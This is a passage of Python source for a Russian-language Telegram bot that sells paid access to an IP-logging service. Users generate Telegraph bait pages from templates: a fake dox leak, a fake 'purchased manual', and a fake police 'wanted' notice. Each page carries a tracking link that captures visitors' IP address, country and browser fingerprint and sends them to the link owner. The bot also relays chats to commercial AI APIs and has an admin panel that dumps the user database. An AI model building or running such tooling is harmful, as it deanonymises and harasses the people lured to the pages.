    kb.add(types.InlineKeyboardButton("📅 1 день — 0.88$", callback_data="pay_1"))
    kb.add(types.InlineKeyboardButton("📅 1 неделя — 1.40$", callback_data="pay_7"))
    kb.add(types.InlineKeyboardButton("📅 1 месяц — 1.82$", callback_data="pay_30"))
    kb.add(types.InlineKeyboardButton("❌ Назад", callback_data="cabinet"))
    safe_edit(call, "<b>💎 Выбери тариф:</b>", kb)

@bot.callback_query_handler(func=lambda c: c.data.startswith("pay_"))
def cb_pay(call):
    uid = call.from_user.id
    days = int(call.data.split("_")[1])
    price = {1: 0.88, 7: 1.40, 30: 1.82}[days]
    if not buy_premium(uid, days, price):
        return bot.answer_callback_query(call.id, "❌ Недостаточно средств", show_alert=True)
    bot.answer_callback_query(call.id, "💎 Premium активирован!", show_alert=True)
    cb_cabinet(call)

# ---------- AI ----------
@bot.callback_query_handler(func=lambda c: c.data == "ai_menu")
def cb_ai_menu(call):
    kb = types.InlineKeyboardMarkup(row_width=1)
    kb.add(types.InlineKeyboardButton("✨ Gemini", callback_data="set_ai_gemini"))
    kb.add(types.InlineKeyboardButton("⚡ Groq", callback_data="set_ai_groq"))
    kb.add(types.InlineKeyboardButton("🦙 OpenRouter", callback_data="set_ai_openrouter"))
    kb.add(types.InlineKeyboardButton("❌ Отмена", callback_data="home"))
    safe_edit(call, "<b>🤖 Выберите нейросеть:</b>", kb)

@bot.callback_query_handler(func=lambda c: c.data.startswith("set_ai_"))
def cb_set_ai(call):
    model = call.data.split("_")[2]
    _active_ai_users[call.from_user.id] = model
    safe_edit(call,
        f"<b>✅ {model.upper()}</b>\n\nПиши вопросы сюда. /start — выход.",
        types.InlineKeyboardMarkup().add(
            types.InlineKeyboardButton("❌ Выйти", callback_data="home")))

@bot.message_handler(func=lambda m: m.from_user.id in _active_ai_users
                    and m.text and not m.text.startswith("/"))
def handle_ai(message):
    uid = message.from_user.id; model = _active_ai_users[uid]
    msg = bot.reply_to(message, "⏳ <i>Думаю...</i>")
    try:
        ans = "Ошибка"
        if model == "gemini":
            res = requests.post(
                f"https://generativelanguage.googleapis.com/v1beta/models/"
                f"gemini-1.5-flash-latest:generateContent?key={GOOGLE_KEY}",
                json={"contents": [{"parts": [{"text": message.text}]}]}, timeout=30)
            ans = res.json()["candidates"][0]["content"]["parts"][0]["text"]
        elif model == "groq":
            res = requests.post("https://api.groq.com/openai/v1/chat/completions",
                headers={"Authorization": f"Bearer {GROQ_KEY}"},
                json={"model": "llama-3.1-8b-instant",
                      "messages": [{"role": "user", "content": message.text}]},
                timeout=30)
            ans = res.json()["choices"][0]["message"]["content"]
        elif model == "openrouter":
            res = requests.post("https://openrouter.ai/api/v1/chat/completions",
                headers={"Authorization": f"Bearer {OPENROUTER_KEY}",
                         "HTTP-Referer": "https://t.me", "X-Title": "Bot"},
                json={"model": "openrouter/free",
                      "messages": [{"role": "user", "content": message.text}]},
                timeout=30)
            ans = res.json()["choices"][0]["message"]["content"]
        safe = ans.replace("<", "&lt;").replace(">", "&gt;")
        bot.edit_message_text(f"<b>🤖 {model.upper()}:</b>\n\n{safe}",
            chat_id=uid, message_id=msg.message_id, disable_web_page_preview=True)
    except Exception as e:
        bot.edit_message_text(f"❌ {e}", chat_id=uid, message_id=msg.message_id)

# ---------- LOGGER ----------
TEMPLATES = {
    "dox": ("Данный человек {title} очень часто пиздел и разбрасывался словами. "
            "Мы решили собрать его данные в кучу и слить вам."),
    "bait": ("Здравствуй, благодарю за покупку мануала от {title}. "
             "Начнём с раздела: безопасность и настройка анонимности."),
    "wanted": ("Наиболее опасный разыскиваемый преступник в Telegram {title}. "
               "МВД России просит помочь в розыске."),
}

@bot.callback_query_handler(func=lambda c: c.data == "logger")
def cb_logger(call):
    if not is_premium(call.from_user.id) and get_user_links_count(call.from_user.id) >= 5:
        return bot.answer_callback_query(call.id, "❌ Лимит 5 ссылок. Premium снимает.",
                                         show_alert=True)
    kb = types.InlineKeyboardMarkup(row_width=1)
    kb.add(types.InlineKeyboardButton("📙 Д0xing", callback_data="tpl_dox"))
    kb.add(types.InlineKeyboardButton("📙 Байты", callback_data="tpl_bait"))
    kb.add(types.InlineKeyboardButton("📙 Розыски", callback_data="tpl_wanted"))
    kb.add(types.InlineKeyboardButton("📙 Свой текст", callback_data="tpl_custom"))
    kb.add(types.InlineKeyboardButton("❌ Назад", callback_data="home"))
    safe_edit(call, "<b>Выберите шаблон:</b>", kb)

@bot.callback_query_handler(func=lambda c: c.data.startswith("tpl_"))
def cb_tpl(call):
    tpl = call.data.split("_", 1)[1]
    if tpl == "custom":
        set_pending(call.from_user.id, "custom_title", {})
        bot.send_message(call.message.chat.id, "Введите заголовок:")
    else:
        set_pending(call.from_user.id, "tpl_title", {"tpl": tpl})
        bot.send_message(call.message.chat.id, "Введите ник/имя:")

# ---------- ADMIN ----------
def admin_menu(chat_id):
    total, premium = user_counts()
    text = (f"<b>👑 Админ</b>\n👥 {total}\n💎 {premium}\n\n"
            f"<b>🗄 БД:</b> <code>{DB_PATH}</code>\n"
            f"<b>🔌 Порт:</b> <code>{HIT_PORT}</code>\n"
            f"<b>🌐 Health:</b> <code>{FADEHOST_URL}/healthz</code>")
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(types.InlineKeyboardButton("👥 Юзеры", callback_data="adm_users_0"))
    kb.add(types.InlineKeyboardButton("🔍 Поиск", callback_data="adm_search"))
    kb.add(types.InlineKeyboardButton("📢 Рассылка", callback_data="adm_broadcast"))
    kb.add(types.InlineKeyboardButton("📦 БД", callback_data="adm_dump"))
    kb.add(types.InlineKeyboardButton("🩺 Диагностика", callback_data="adm_diag"))
    bot.send_message(chat_id, text, reply_markup=kb)

@bot.message_handler(commands=["admin"])
def cmd_admin(m):
    if m.chat.id in ADMIN_IDS:
        admin_menu(m.chat.id)

@bot.callback_query_handler(func=lambda c: c.data == "adm_diag")
def cb_adm_diag(call):
    port_env = os.environ.get("PORT", "не задан")
    db_exists = os.path.exists(DB_PATH)
    db_size = os.path.getsize(DB_PATH) if db_exists else 0
    text = (
        f"<b>🩺 Диагностика</b>\n\n"
        f"<b>Порт:</b> <code>{HIT_PORT}</code> (env PORT={port_env})\n"
        f"<b>БД:</b> <code>{DB_PATH}</code>\n"
        f"<b>Размер БД:</b> {db_size} байт\n"
        f"<b>Host:</b> <code>{socket.gethostname()}</code>\n"
        f"<b>PID:</b> {os.getpid()}\n\n"
        f"<b>Проверки:</b>\n"
        f"1. Открой в браузере:\n<code>{FADEHOST_URL}/healthz</code>\n"
        f"   Должно быть: <code>{{\"ok\":true,\"port\":{HIT_PORT},...}}</code>\n"
        f"   Если 404/502 — fadehost не роутит на порт {HIT_PORT}.\n\n"
        f"2. <b>test_card</b> ниже — синтетический хит.\n"
        f"3. <b>wh_test</b> — POST через fadehost."
    )
    kb = types.InlineKeyboardMarkup(row_width=1)
    kb.add(types.InlineKeyboardButton("🎯 test_card", callback_data="diag_card"))
    kb.add(types.InlineKeyboardButton("🔗 wh_test", callback_data="diag_wh"))
    kb.add(types.InlineKeyboardButton("📄 bot.log", callback_data="diag_log"))
    kb.add(types.InlineKeyboardButton("↩️ Назад", callback_data="adm_back"))
    safe_edit(call, text, kb)

@bot.callback_query_handler(func=lambda c: c.data == "diag_card")
def cb_diag_card(call):
    bot.answer_callback_query(call.id)
    ctx = {
        "owner": call.from_user.id, "hits": 999, "link_title": "TEST_CARD",
        "slug": "TESTCARD", "ip": "1.2.3.4", "country": "TEST",
        "title": "test", "user": "diag",
        "fp": {"ua": "test-agent/1.0", "screen": "1920x1080x24",
               "timezone": "Europe/Moscow", "lang": "ru"},
    }
    threading.Thread(target=_deliver_hit, args=(ctx,), daemon=True).start()
    bot.send_message(call.message.chat.id, "⏳ отправляю…")

@bot.callback_query_handler(func=lambda c: c.data == "diag_log")
def cb_diag_log(call):
    bot.answer_callback_query(call.id)
    try:
        with open("bot.log", "rb") as f:
            f.seek(0, 2); size = f.tell()
            f.seek(max(0, size - 100_000))
            data = f.read()
        bio = io.BytesIO(data); bio.name = "bot.log"
        bot.send_document(call.message.chat.id, bio, caption=f"bot.log, {size} байт")
    except Exception as e:
        bot.send_message(call.message.chat.id, f"❌ {e}")

@bot.callback_query_handler(func=lambda c: c.data == "diag_wh")
def cb_diag_wh(call):
    bot.answer_callback_query(call.id)
    test_slug = "TEST" + secrets.token_hex(3).upper()
    msg = bot.send_message(call.message.chat.id,
        f"⏳ POST {FADEHOST_URL}/webhook_hit\nslug={test_slug}")

    def run():
        payload = {"ip": "127.0.0.1", "slug": test_slug, "country": "T",
                   "title": "wh_test", "user": "admin", "fp": {"ua": "wh-test"}}
        try:
            r = requests.post(f"{FADEHOST_URL}/webhook_hit",
                headers={"Content-Type": "application/json", "X-Secret": HIT_SECRET},
                json=payload, timeout=25)
            hint = {
                200: "✅ Цепь рабочая. Если карточка не пришла — slug 'TEST...' не в links, это норма для теста.",
                403: "❌ HIT_SECRET не совпал. Сверь main.py и worker.js.",
                404: "❌ fadehost не роутит /webhook_hit. Смотри настройку path.",
                429: "⚠️ rate limit.",
            }.get(r.status_code, "5xx = fadehost↔бот рвётся.")
            bot.edit_message_text(
                f"<b>Ответ fadehost:</b> <code>{r.status_code}</code>\n\n{hint}\n\n"
                f"<b>body:</b>\n<code>{html.escape(r.text[:400])}</code>",
                chat_id=call.message.chat.id, message_id=msg.message_id,
                disable_web_page_preview=True)
        except requests.exceptions.Timeout:
            bot.edit_message_text(
                f"⏱ <b>Таймаут 25с</b>\n\n"
                f"fadehost не достаёт бота на порту {HIT_PORT}.\n"
                f"Проверь: открывается ли {FADEHOST_URL}/healthz в браузере.",
                chat_id=call.message.chat.id, message_id=msg.message_id)
        except requests.exceptions.ConnectionError as e:
            bot.edit_message_text(
                f"❌ ConnectionError:\n<code>{html.escape(str(e)[:200])}</code>",
                chat_id=call.message.chat.id, message_id=msg.message_id)
        except Exception as e:
            bot.edit_message_text(
                f"❌ {type(e).__name__}: {html.escape(str(e)[:200])}",
                chat_id=call.message.chat.id, message_id=msg.message_id)

    threading.Thread(target=run, daemon=True).start()

@bot.message_handler(commands=["hit_test"])
def cmd_hit_test(m):
    if m.chat.id not in ADMIN_IDS: return
    parts = m.text.split(maxsplit=1)
    if len(parts) < 2: return bot.reply_to(m, "usage: /hit_test <slug>")
    slug = parts[1].strip()
    data = {"ip": "1.2.3.4", "slug": slug, "country": "RU",
            "title": "hit_test", "user": "admin",
            "fp": {"ua": "hit-test/1.0", "timezone": "Europe/Moscow"}}
    ctx = _accept_hit(data)
    if not ctx:
        return bot.reply_to(m, f"❌ slug '{slug}' не в links. Проверь /admin → Мои ссылки.")
    threading.Thread(target=_deliver_hit, args=(ctx,), daemon=True).start()
    bot.reply_to(m, f"✅ owner={ctx['owner']} hits={ctx['hits']} — карточка в фоне")

@bot.message_handler(commands=["set_token"])
def cmd_set_token(m):
    if m.chat.id not in ADMIN_IDS: return
    parts = m.text.split(maxsplit=1)
    if len(parts) < 2:
        return bot.reply_to(m, "usage: /set_token <telegraph_access_token>")
    tok = parts[1].strip()
    if len(tok) < 20:
        return bot.reply_to(m, "❌ Слишком короткий.")
    set_setting("telegraph_token", tok)
    global _telegraph_obj
    with _telegraph_lock:
        _telegraph_obj = None
    try:
        t = Telegraph(access_token=tok)
        p = t.create_page(title="token_test", html_content="<p>ok</p>")
        bot.reply_to(m, f"✅ Токен рабочий: https://telegra.ph/{p['path']}")
    except Exception as e:
        bot.reply_to(m, f"⚠️ Сохранён, но тест не прошёл: {e}")

@bot.callback_query_handler(func=lambda c: c.data == "adm_back")
def cb_adm_back(call):
    try: bot.delete_message(call.message.chat.id, call.message.message_id)
    except Exception: pass
    admin_menu(call.message.chat.id)

@bot.callback_query_handler(func=lambda c: c.data.startswith("adm_users_"))
def cb_adm_users(call):
    page = int(call.data.split("_")[2]); offset = page * 10
    users = get_all_users(limit=10, offset=offset)
    total = get_total_users_count()
    kb = types.InlineKeyboardMarkup(row_width=1)
    for u in users:
        status = "🚫" if u["banned"] else ("🧊" if u["frozen"] else "")
        name = f"@{u['username']}" if u["username"] else str(u["user_id"])
        kb.add(types.InlineKeyboardButton(
            f"{name} | {u['balance']:.2f}$ {status}",
            callback_data=f"adm_u_{u['user_id']}_{page}"))
    nav_kb = types.InlineKeyboardMarkup(row_width=2); btns = []
    if page > 0:
        btns.append(types.InlineKeyboardButton("⬅️",
            callback_data=f"adm_users_{page-1}"))
    if offset + 10 < total:
        btns.append(types.InlineKeyboardButton("➡️",
            callback_data=f"adm_users_{page+1}"))
    if btns: nav_kb.add(*btns)
    nav_kb.add(types.InlineKeyboardButton("⬅️ Админка", callback_data="adm_back"))
    safe_edit(call, f"<b>👥 Юзеры (стр. {page+1})</b>", kb)
    bot.send_message(call.message.chat.id, "Навигация:", reply_markup=nav_kb)

def _show_card(chat_id, uid, page):
    user = get_user_info(uid)
    if not user:
        return bot.send_message(chat_id, f"❌ {uid} не в БД.")
    prem = (datetime.fromtimestamp(user["premium_until"]).strftime("%d.%m.%Y")
            if user["premium_until"] > time.time() else "Нет")
    text = (f"<b>👤 {uid}</b>\n@{user['username'] or '-'} | {user['phone']}\n"
            f"Баланс: {get_balance(uid):.2f}$\nPremium: {prem}\nIP: {user['ip']}")
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(types.InlineKeyboardButton("💰", callback_data=f"adm_bal_{uid}_{page}"),
           types.InlineKeyboardButton("💎", callback_data=f"adm_prem_{uid}_{page}"))
    kb.add(types.InlineKeyboardButton("⬅️", callback_data=f"adm_users_{page}"))
    bot.send_message(chat_id, text, reply_markup=kb)

@bot.callback_query_handler(func=lambda c: c.data.startswith("adm_u_"))
def cb_adm_u(call):
    p = call.data.split("_")
    _show_card(call.message.chat.id, int(p[2]), int(p[3]))
    bot.answer_callback_query(call.id)

@bot.callback_query_handler(func=lambda c: c.data == "adm_search")
def cb_adm_search(call):
    set_pending(call.from_user.id, "adm_search", {})
    bot.send_message(call.message.chat.id, "ID или @username:")

def _do_search(message):
    q = (message.text or "").strip().lstrip("@")
    if not q: return bot.reply_to(message, "❌ Пусто.")
    with _conn() as c:
        if q.isdigit():
            user = c.execute("SELECT user_id FROM users WHERE user_id=?", (int(q),)).fetchone()
        else:
            user = c.execute("SELECT user_id FROM users WHERE username=?", (q,)).fetchone()
    if user: _show_card(message.chat.id, user["user_id"], 0)
    else: bot.reply_to(message, "❌ Не найден.")

@bot.callback_query_handler(func=lambda c: c.data.startswith("adm_bal_"))
def cb_adm_bal(call):
    p = call.data.split("_")
    set_pending(call.from_user.id, "adm_bal",
                {"uid": int(p[2]), "page": int(p[3])})
    bot.send_message(call.message.chat.id, f"Сумма для {p[2]}:")

@bot.callback_query_handler(func=lambda c: c.data.startswith("adm_prem_"))
def cb_adm_prem(call):
    p = call.data.split("_")
    set_pending(call.from_user.id, "adm_prem",
                {"uid": int(p[2]), "page": int(p[3])})
    bot.send_message(call.message.chat.id, f"Дней для {p[2]}:")

@bot.callback_query_handler(func=lambda c: c.data == "adm_broadcast")
def cb_adm_bc(call):
    set_pending(call.from_user.id, "adm_broadcast", {})
    bot.send_message(call.message.chat.id, "Текст рассылки:")

def _do_bc(message):
    if not message.text or message.text.startswith("/"):
        return bot.reply_to(message, "❌ Отменено.")
    text = message.text[:4096]
    with _conn() as c:
        users = [r["user_id"] for r in c.execute("SELECT user_id FROM users WHERE banned=0")]
    ok = fail = 0
    for i, u in enumerate(users, 1):
        try: bot.send_message(u, text); ok += 1
        except Exception: fail += 1
        if i % 25 == 0: time.sleep(1)
    bot.reply_to(message, f"✅ {ok} / ❌ {fail}")

@bot.callback_query_handler(func=lambda c: c.data == "adm_dump")
def cb_adm_dump(call):
    try:
        with open(DB_PATH, "rb") as f:
            bot.send_document(call.message.chat.id, f)
    except Exception as e:
        bot.send_message(call.message.chat.id, f"❌ {e}")

# ---------- CATCH-ALL PENDING ----------
def _is_pending_step(m):
    if get_pending_kind(m.from_user.id) is None: return False
    txt = m.text or ""
    return not (txt.startswith("/") and txt.strip() != "/skip")

@bot.message_handler(func=_is_pending_step)
def _pending_step(message):
    uid = message.from_user.id
    kind, data = pop_pending(uid)
    if kind is None: return
    txt = (message.text or "").strip()

    if kind == "tpl_title":
        set_pending(uid, "tpl_img", {"tpl": data["tpl"], "title": txt[:80]})
        bot.send_message(message.chat.id, "URL картинки (или /skip):")
    elif kind == "tpl_img":
        img = None if txt == "/skip" else txt
        if img and not img.startswith("http"): img = None
        text = TEMPLATES[data["tpl"]].format(title=data["title"])
        msg, _ = make_article(data["title"], text, img, uid)
        bot.send_message(message.chat.id, msg)
    elif kind == "custom_title":
        set_pending(uid, "custom_text", {"title": txt[:80]})
        bot.send_message(message.chat.id, "Введите текст:")
    elif kind == "custom_text":
        set_pending(uid, "custom_img",
                    {"title": data["title"], "text": message.text or ""})
        bot.send_message(message.chat.id, "URL картинки (или /skip):")
    elif kind == "custom_img":
        img = None if txt == "/skip" else txt
        if img and not img.startswith("http"): img = None
        msg, _ = make_article(data["title"], data.get("text", ""), img, uid)
        bot.send_message(message.chat.id, msg)
    elif kind == "adm_bal":
        try: amt = float(txt.replace(",", "."))
        except (ValueError, AttributeError):
            set_pending(uid, kind, data)
            return bot.reply_to(message, "❌ Не число.")
        add_balance(data["uid"], amt)
        bot.reply_to(message, f"✅ {amt:+.2f}$ → {data['uid']}")
    elif kind == "adm_prem":
        try: days = int(txt)
        except (ValueError, AttributeError):
            set_pending(uid, kind, data)
            return bot.reply_to(message, "❌ Не число.")
        give_premium(data["uid"], days)
        bot.reply_to(message, f"✅ +{days} → {data['uid']}")
    elif kind == "adm_search":
        _do_search(message)
    elif kind == "adm_broadcast":
        _do_bc(message)

# ---------- ENTRY ----------
if __name__ == "__main__":
    logging.info(f"BOOT pid={os.getpid()} host={socket.gethostname()}")
    logging.info(f"DB_PATH={DB_PATH}  HIT_PORT={HIT_PORT}  "
                 f"env PORT={os.environ.get('PORT', 'n/a')}")
    db_init()
    try:
        bot.delete_webhook(drop_pending_updates=False)
    except Exception as e:
        logging.warning(f"delete_webhook: {e}")
    threading.Thread(target=reminder_worker, daemon=True).start()
    threading.Thread(target=_start_hit_server, daemon=True).start()
    logging.info("bot polling…")
    bot.infinity_polling(none_stop=True, interval=0, timeout=30)
